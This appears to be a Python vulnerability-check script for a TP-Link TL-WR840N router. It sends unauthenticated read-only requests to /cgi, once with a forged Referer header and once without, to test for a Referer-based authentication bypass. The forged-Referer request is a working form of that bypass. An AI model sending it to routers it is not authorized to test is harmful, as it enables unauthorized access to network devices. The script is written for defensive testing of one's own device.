#!/usr/bin/env python3
"""
auth_bypass_test.py — NON-DESTRUCTIVE check for CVE-2018-11714 style
Referer-based auth bypass on a self-owned TL-WR840N.

Idea: CVE-2018-11714 let an UNAUTHENTICATED client reach protected /cgi
actions because the firmware trusted the `Referer` header instead of a real
session. This probe sends a *read-only* ACT_GET for device info with NO session
cookie, once WITH the forged Referer and once WITHOUT, and compares.

  - If the router returns the IGD_DEV_INFO data  -> bypass PRESENT (vulnerable)
  - If it rejects / asks to re-login / errors     -> bypass ABSENT (patched)

Read-only (ACT_GET=1). Nothing is written or changed. Run only against a
device you own on an isolated network.
"""

import sys
import urllib.request

IP = sys.argv[1] if len(sys.argv) > 1 else "192.168.0.104"

# ACT_GET=1 read of a protected object. Body is TP-Link's /cgi request format.
BODY = (
    "[IGD_DEV_INFO#0,0,0,0,0,0#0,0,0,0,0,0]0,4\r\n"
    "modelName\r\n"
    "description\r\n"
    "softwareVersion\r\n"
    "hardwareVersion\r\n"
)
URL = f"http://{IP}/cgi?1"


def probe(label, with_referer):
    headers = {"Content-Type": "text/plain", "User-Agent": "Mozilla/5.0"}
    if with_referer:
        headers["Referer"] = f"http://{IP}/"
    req = urllib.request.Request(URL, data=BODY.encode(), headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=6) as r:
            code, body = r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        code, body = e.code, e.read().decode(errors="replace")
    except Exception as e:
        code, body = "ERR", str(e)
    print(f"\n### {label} (Referer={'yes' if with_referer else 'no'})")
    print(f"HTTP {code}")
    print("body (first 400 chars):")
    print(body[:400] if body else "(empty)")
    return code, (body or "")


def main():
    print(f"[*] Target: {URL}  (unauthenticated, read-only ACT_GET)")
    c1, b1 = probe("no-Referer baseline", with_referer=False)
    c2, b2 = probe("forged-Referer attempt", with_referer=True)

    print("\n" + "=" * 60)
    leaked = "IGD_DEV_INFO" in b2 or "modelName" in b2 or "$.ret=0" in b2
    if leaked:
        print("[!!] Device info returned WITHOUT login -> auth bypass PRESENT")
    else:
        print("[OK] Protected read was rejected -> auth bypass NOT present (patched)")
    print("     Compare the two responses above to see what the Referer changed.")


if __name__ == "__main__":
    main()
